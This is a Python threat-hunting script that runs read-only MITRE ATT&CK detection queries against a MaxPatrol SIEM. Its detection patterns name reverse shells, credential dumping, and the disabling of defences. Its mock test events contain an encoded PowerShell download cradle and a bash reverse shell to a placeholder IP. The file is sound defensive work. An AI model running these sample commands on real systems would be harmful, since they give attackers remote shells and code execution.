"""Proactive read-only Threat Hunting over MaxPatrol SIEM.

Runs bounded MITRE ATT&CK hunt queries, suppresses verified safe baseline patterns,
and surfaces prioritized hunting leads without modifying SIEM state.
"""
from __future__ import annotations

import argparse
from collections import defaultdict
import json
import sys
import time

from connection import classify
from fast_evidence import known_pattern
from forensics_ti import analyze_state
from runtime_paths import enable_backend
from trace_fast import extract, rows, safe, vn

HUNT_PACKS: tuple[dict, ...] = (
    {
        "id": "HUNT-01",
        "pack": "windows",
        "technique": "T1059.001",
        "title": "Encoded PowerShell & Download Cradles",
        "pdql": '(object.process.cmdline ilike "%-enc%" or object.process.cmdline ilike "%EncodedCommand%" or object.process.cmdline ilike "%DownloadString%") and (object.process.name ilike "%powershell%" or object.process.name ilike "%pwsh%")',
    },
    {
        "id": "HUNT-02",
        "pack": "windows",
        "technique": "T1105/T1218",
        "title": "LOLBins Transfer / Proxy Execution",
        "pdql": 'object.process.name in ["certutil.exe", "mshta.exe", "bitsadmin.exe", "regsvr32.exe"] and action = "start"',
    },
    {
        "id": "HUNT-03",
        "pack": "all",
        "technique": "T1003",
        "title": "Credential Access Indicators",
        "pdql": 'object.process.cmdline ilike "%sekurlsa%" or object.process.cmdline ilike "%procdump%" or object.process.cmdline ilike "%/etc/shadow%" or object.process.cmdline ilike "%lsadump%"',
    },
    {
        "id": "HUNT-04",
        "pack": "linux",
        "technique": "T1059.004",
        "title": "Linux Reverse Shell / Pipe-to-Shell",
        "pdql": 'object.process.cmdline ilike "%/dev/tcp/%" or object.process.cmdline ilike "%| bash%" or object.process.cmdline ilike "%| sh%" or object.process.cmdline ilike "%pty.spawn%"',
    },
    {
        "id": "HUNT-05",
        "pack": "all",
        "technique": "T1562",
        "title": "Defense Evasion / Tampering",
        "pdql": 'object.process.cmdline ilike "%delete shadows%" or object.process.cmdline ilike "%DisableRealtimeMonitoring%" or object.process.cmdline ilike "%ufw disable%" or object.process.cmdline ilike "%iptables -F%"',
    },
    {
        "id": "HUNT-06",
        "pack": "k8s",
        "technique": "T1611",
        "title": "Container Escape / Memory Execution",
        "pdql": 'object.process.cmdline ilike "%memfd_create%" or object.process.cmdline ilike "%nsenter%" or object.process.cmdline ilike "%docker.sock%"',
    },
)


def _mock_events(hunt_id: str) -> list[dict]:
    if hunt_id == "HUNT-01":
        return [{
            "time": "2026-12-26T04:10:00Z",
            "event_src": {"host": "win-app-02"},
            "subject": {"account": {"name": "svc_deploy"}},
            "object": {"process": {"id": 4412, "parent": {"id": 2201, "cmdline": "winword.exe"},
                                   "cmdline": "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADcANwAvAHAAJwApAA=="}},
        }]
    if hunt_id == "HUNT-04":
        return [{
            "time": "2026-12-26T04:15:00Z",
            "event_src": {"host": "lnx-web-01"},
            "subject": {"account": {"name": "www-data"}},
            "object": {"process": {"id": 9102, "parent": {"id": 880, "cmdline": "nginx"},
                                   "cmdline": "bash -c 'bash -i >& /dev/tcp/203.0.113.55/4444 0>&1'"}},
        }]
    return []


def run_hunt(hours: int = 24, pack: str = "all", limit: int = 50, mock: bool = False, client=None) -> dict:
    """Execute read-only hunting pack queries and return grouped, scored leads."""
    started = time.monotonic()
    selected = [h for h in HUNT_PACKS if pack == "all" or h["pack"] in (pack, "all")]
    if not mock and client is None:
        root = enable_backend()
        from trace_incident import create_mp_client, load_env
        load_env(root / ".env")
        client = create_mp_client()

    end = int(time.time())
    start = end - max(1, hours) * 3600
    leads: list[dict] = []
    errors: list[dict] = []

    for rule in selected:
        if time.monotonic() - started > 50:
            errors.append({"hunt_id": rule["id"], "code": "DEADLINE"})
            break
        try:
            raw = _mock_events(rule["id"]) if mock else rows(client.search_events_window(rule["pdql"], start, end, limit=limit))
        except Exception as exc:
            code = classify(exc)
            errors.append({"hunt_id": rule["id"], "code": code})
            if code in ("HTTP_401", "HTTP_403", "HTTP_429", "DNS", "TLS_CERT", "WIN_10013"):
                break
            continue

        grouped: dict[tuple[str, str], list[dict]] = defaultdict(list)
        for item in raw:
            ev = extract(item)
            if not ev or known_pattern(ev):
                continue
            grouped[(ev.get("host", "unknown"), ev.get("user", "unknown"))].append(ev)

        for (host, user), events in grouped.items():
            forensics = analyze_state({"anchors": events, "context": {}})
            sample = events[0]
            leads.append({
                "hunt_id": rule["id"],
                "technique": rule["technique"],
                "title": rule["title"],
                "host": host,
                "user": user,
                "count": len(events),
                "first_seen": vn(sample.get("time")),
                "sample_cmd": safe(sample.get("cmd", ""))[:240],
                "sample_parent": safe(sample.get("parent", ""))[:180],
                "decoded_payloads": forensics["decoded_payloads"],
                "mitre_techniques": forensics["mitre_techniques"],
                "public_iocs": forensics["public_iocs"],
            })

    return {
        "mode": "MOCK" if mock else "SIEM_READONLY",
        "hours": hours,
        "pack": pack,
        "rules_checked": len(selected),
        "leads": leads,
        "errors": errors,
        "seconds": round(time.monotonic() - started, 2),
    }


def main() -> int:
    ap = argparse.ArgumentParser(description="Proactive read-only SIEM Threat Hunting")
    ap.add_argument("--hours", type=int, default=24)
    ap.add_argument("--pack", choices=("all", "windows", "linux", "k8s"), default="all")
    ap.add_argument("--limit", type=int, default=50)
    ap.add_argument("--mock", action="store_true")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    res = run_hunt(hours=args.hours, pack=args.pack, limit=args.limit, mock=args.mock)
    if args.json:
        print(json.dumps(res, ensure_ascii=False))
        return 0
    print(f"[HUNT {res['mode']}] {res['hours']}h | pack={res['pack']} | {len(res['leads'])} leads | {res['seconds']}s")
    for lead in res["leads"]:
        print(f"- {lead['hunt_id']} ({lead['technique']}) | {lead['host']} | {lead['user']} | hits={lead['count']} | {lead['first_seen']}")
        if lead["sample_cmd"]:
            print(f"  cmd: {lead['sample_cmd']}")
        for d in lead["decoded_payloads"]:
            print(f"  decoded({d['encoding']}): {d['decoded']}")
    for err in res["errors"]:
        print(f"! {err['hunt_id']} -> {err['code']}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
